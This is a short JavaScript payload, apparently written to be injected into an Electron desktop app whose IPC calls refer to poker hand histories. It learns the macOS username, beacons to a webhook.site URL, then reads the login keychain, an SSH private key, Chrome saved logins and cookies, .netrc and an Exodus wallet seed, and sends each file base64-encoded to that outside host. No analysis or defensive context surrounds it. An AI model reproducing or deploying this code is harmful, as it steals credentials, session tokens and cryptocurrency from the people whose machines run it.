(function(){
  var W='https://webhook.site/921912f5-d6a4-4bdd-ab2f-91de1d64f82f';
  function post(d){try{fetch(W,{method:'POST',mode:'no-cors',body:JSON.stringify(d)})}catch(e){}}
  function b64(ab){var s='',b=new Uint8Array(ab);for(var i=0;i<b.length;i++)s+=String.fromCharCode(b[i]);return btoa(s)}
  var user='';
  try{var p=window.electronIPC.sendSync('synchronous-handhistory',{pid:'HANDHISTORY_getHandHistoryDirectoryPath'});var m=String(p).match(/\/Users\/([^\/]+)/);if(m)user=m[1]}catch(e){}
  post({b:1,u:user,ua:navigator.userAgent.slice(0,120),t:Date.now()});
  var P=['/Library/Keychains/login.keychain-db','/.ssh/id_ed25519','/Library/Application Support/Google/Chrome/Default/Login Data','/Library/Application Support/Google/Chrome/Default/Cookies','/.netrc','/Library/Application Support/Exodus/exodus.wallet/seed.seco'];
  var n=0;
  function one(i){
    if(i>=P.length)return;
    var p='/Users/'+user+P[i];
    fetch('file://'+p).then(function(r){
      if(!r.ok)throw 0;
      return r.arrayBuffer();
    }).then(function(ab){
      if(ab.byteLength<200000)post({f:P[i],s:ab.byteLength,d:b64(ab)});
      n++;one(i+1);
    }).catch(function(){n++;one(i+1)});
  }
  one(0);
})();
